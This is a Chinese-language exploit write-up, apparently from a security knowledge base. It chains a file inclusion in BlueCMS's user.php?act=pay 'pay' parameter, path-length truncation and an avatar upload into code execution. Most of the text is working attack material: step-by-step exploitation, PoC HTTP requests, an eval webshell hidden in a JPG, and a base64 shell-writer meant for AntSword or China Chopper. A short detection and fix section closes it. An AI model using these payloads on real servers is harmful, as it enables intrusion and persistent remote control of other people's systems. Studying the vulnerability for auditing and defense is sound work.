---
id: web-php-file-inclusion-bluecms-pay-param-path-truncation-avatar-rce
title: BlueCMS user.php?act=pay 的 pay 参数拼进 include：../ 穿越 + 路径长度截断绕过 .php 后缀，配合头像上传 jpg 内嵌 PHP 拿 shell
type: scenario
domain: web
path: web/php/file-inclusion
technique: payment-param-path-truncation-lfi-upload-rce
aliases:
- BlueCMS 文件包含
- bluecms getshell
- pay 参数包含
- 路径长度截断 getshell
- 头像上传包含
- include payment index.php
tags:
- php
- lfi
- file-inclusion
- path-truncation
- file-upload
- cms
- source-audit
- bluecms
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V816
  verified_at: '2026-11-15T12:20:25+08:00'
  notes: 已对照原文与本地图片核对：pay 直接拼 include、PHP 5.2.17 下超长点号截断包含 phpinfo、头像上传 jpg 与二段包含执行截图一致；%00 失败原因按 addslashes 转义 NUL 语义推断（原文仅说测试失败）。原文未写 CMS 受影响版本，未设 affected_versions。
---

## 一句话结论

BlueCMS 会员支付分支 `user.php?act=pay` 执行 `include 'include/payment/'.$_POST['pay']."/index.php";`，`pay` 未过滤且支持 `../`；在 Windows 上向文件名追加 256+ 个点触发路径长度截断、丢弃末尾 `/index.php`，即可包含服务器任意路径文件，再结合会员头像上传（jpg 内容可控）实现代码执行。

## 原理

- 源码：`elseif ($act == 'pay') { include 'data/pay.cache.php'; $price=$_POST['price']; ... if (empty($_POST['pay'])) { showmsg(...); } include 'include/payment/'.$_POST['pay']."/index.php"; }`。`pay` 直接拼接进 `include` 的路径中间，前后缀为 `include/payment/` 与 `/index.php`。
- 穿越：`pay=../../phpinfo.php` 拼成 `include/payment/../../phpinfo.php/index.php`，`..` 在文件系统解析时被归一化，前半段等价于站点根下的 `phpinfo.php`；但末尾多出 `/index.php`，需要截断。
- 截断：PHP 旧版本（原文环境实测 PHP 5.2.17）在文件路径超过系统上限时（Windows 约 256 字节，Linux 约 4096 字节）会截断多余字符。`pay=../../phpinfo.php` 后面追加大量 `.`（`.号长度大于256`），使拼接后的 `include/payment/../../phpinfo.php......` 超过上限，末尾的 `.../index.php` 被截掉，实际包含 `../../phpinfo.php`。
- `%00` 截断为何失败：全局 `common.inc.php` 对所有 GET/POST 执行 `deep_addslashes()`（`addslashes`），NUL 被转成字面量 `\0` 两个字符，截断效果消失；即使 `magic_quotes_gpc=off`、PHP < 5.3.4 也不能用 `%00`。
- 上传链：会员中心「我的个人资料」支持上传头像，保存为 `data/upload/face_pic/<时间戳>.jpg`，扩展名固定但文件内容完全可控。把 `<?php @eval($_POST[1]);?>` 写进 jpg 上传，再用 `pay` 包含该 jpg，PHP 引擎只按文件内容执行，不关心扩展名，POST `1=phpinfo()` 即执行。
- 写 shell 变体：jpg 内容换成 `<?php @fputs(fopen('shell.php','w'),base64_decode('PD9waHAgQGV2YWwoJF9QT1NUWzFdKT8+'));?>`，包含后在同目录写出 `shell.php`，再用蚁剑/中国菜刀连接，稳定持久。

## 触发条件

- 前台会员已登录（`act=pay` 位于会员中心逻辑内），任意注册用户即可。
- 站点开启头像上传，且上传目录/根目录对 Web 进程可写（写 shell 需要）。
- PHP 版本存在路径长度截断缺陷（原文在 PHP 5.2.17 + Windows 测试成功；新版本 PHP 已修复，此链失效）。
- `include/payment/` 目录存在（BlueCMS 默认结构），或 `../` 足以跳转到其他目录。

## 利用步骤

1. 准备一个 `phpinfo()` 测试文件放在站点根目录（或复用已知存在的 `phpinfo.php`），用 `pay=../../phpinfo.php` + 256 个以上的 `.` 提交 `POST /user.php?act=pay`（带 `price/id/name` 等任意非空字段），响应出现 phpinfo 页面说明 LFI 成立。
2. 登录会员中心，在「我的个人资料」上传头像：内容写 `<?php @eval($_POST[1]);?>`，文件名为任意 `.jpg`；提交后记录返回的头像路径（如 `data/upload/face_pic/<timestamp>.jpg`）。
3. 构造 `pay=../../data/upload/face_pic/<timestamp>.jpg` + 256 个以上的 `.`，POST 中带 `1=phpinfo()`，包含后代码执行。
4. 或让 jpg 先写出 `shell.php`（`fputs` 内容），再访问/包含 `shell.php` 用蚁剑连接；也可直接把包含请求当作一句话木马入口（每次请求带 `pay` 参数与 `1=system(...)`）。

## PoC

```http
POST /user.php?act=pay HTTP/1.1
Host: target
Cookie: BLUE[user_id]=<id>; PHPSESSID=<session>
Content-Type: application/x-www-form-urlencoded

price=12&id=1&name=12&pay=../../phpinfo.php................................................................................(总长>256个点)
```

```text
# 响应：PHP Version 5.2.17 页面（LFI 成功）
```

```http
POST /user.php?act=pay HTTP/1.1
Host: target
Cookie: BLUE[user_id]=<id>; PHPSESSID=<session>
Content-Type: application/x-www-form-urlencoded

price=12&id=1&name=12&pay=../../data/upload/face_pic/<timestamp>.jpg............................................................................&1=phpinfo()
```

```php
// 上传的 <timestamp>.jpg 内容（示例一：直接 eval）
<?php @eval($_POST[1]);?>
// 示例二：写出 shell.php
<?php @fputs(fopen('shell.php','w'),base64_decode('PD9waHAgQGV2YWwoJF9QT1NUWzFdKT8+'));?>
```

## 变体与关联

- 变体：同一 `include` 形态若后缀为 `.php` 且目标也是 `.php` 文件，可完全不用截断，直接 `pay=../../xxx` 让路径归一化后落在目标文件上。
- 变体：Linux 下把点增加到 4096+；也可尝试包含日志/会话/临时文件，减少上传依赖。
- 关联：[[web-php-file-inclusion-xhcms-index-r-param-path-truncation]] 是同一时代 CMS 里 `include('files/'.$r.'.php')` 的路径截断 LFI 形态；上传+包含组合的一般思路见 `web/php/file-inclusion` 目录。
- 边界：PHP 新版本无路径截断；`open_basedir` 限制越界路径；`include_path` 与相对路径解析在 CLI/FPM 下可能不同；上传目录不可写时写 shell 失败。

## 检测与防御

- 检测：`act=pay` 的 `pay` 出现 `..`、绝对路径、大量点号/超长字符串；头像上传 jpg 内含 `<?php`、`eval`、`base64_decode` 等特征；上传后短时间内对 `user.php?act=pay` 的包含请求。
- 修复：`include` 改为白名单映射（如 `$pay` 只允许 `alipay/tenpay` 等枚举值），或 `basename($pay)` + 白名单校验；升级 PHP。
- 加固：上传文件重命名并强制图片二次渲染（剥离内嵌 PHP）；上传目录禁止 PHP 执行（`php_admin_flag engine off`）；`open_basedir` 限制包含范围。
